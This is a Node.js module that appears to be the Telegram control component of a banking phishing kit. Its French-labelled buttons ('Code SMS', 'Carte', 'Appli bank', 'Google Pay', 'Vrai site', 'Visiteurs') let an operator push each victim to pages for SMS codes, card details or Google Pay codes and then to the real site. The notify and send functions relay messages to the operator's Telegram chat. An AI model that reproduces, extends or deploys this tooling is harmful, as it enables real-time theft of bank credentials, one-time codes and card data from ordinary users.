'use strict';
function esc(v) {
  return String(v == null ? '' : v).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}
function token() { return String(require('./store').tgGet().botToken || '').trim(); }
function chat() { return String(require('./store').tgGet().chatId || '').split(',')[0].trim(); }

function api(method, payload) {
  const t = token();
  if (!t) return Promise.resolve({ ok: false, error: 'no token' });
  return fetch('https://api.telegram.org/bot' + t + '/' + method, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload || {})
  }).then(function (r) { return r.json(); }).catch(function (e) { return { ok: false, error: e.message }; });
}

const BUTTONS = [
  [['HOLD', 'Attente'], ['OTP', 'Code SMS'], ['CC', 'Carte'], ['APP', 'Appli bank'], ['PROC', 'Traitement'], ['LOAD', 'Chargement']],
  [['PAY', 'Paiement'], ['GPAY', 'Google Pay'], ['GPAY2', 'Code G Pay'], ['INDEX', 'Formulaire'], ['REFUSED', 'Refusee']],
  [['SITE', 'Vrai site'], ['CLOSE', 'Fermer'], ['TAB', 'Pleine page']],
  [['STATUS', 'Visiteurs']]
];

function kb(id, chosen) {
  return {
    inline_keyboard: BUTTONS.map(function (row) {
      return row.map(function (pair) {
        return {
          text: (pair[0] === chosen ? '*' : '') + pair[1],
          callback_data: 'act:' + id + ':' + pair[0]
        };
      });
    })
  };
}

function send(text, reply) { return api('sendMessage', { chat_id: chat(), text: text, parse_mode: 'HTML', disable_web_page_preview: true, reply_markup: reply }); }
function edit(chatId, msgId, text, reply) { return api('editMessageText', { chat_id: chatId, message_id: msgId, text: text, parse_mode: 'HTML', disable_web_page_preview: true, reply_markup: reply }); }
function answer(id, text) { return api('answerCallbackQuery', { callback_query_id: id, text: text || '' }); }
function notify(text) { if (!token()) return Promise.resolve({ ok: false, error: 'no token' }); if (!chat()) return Promise.resolve({ ok: false, error: 'no chat' }); return send(text); }

module.exports = { esc: esc, api: api, kb: kb, send: send, edit: edit, answer: answer, notify: notify, chat: chat, BUTTONS: BUTTONS };
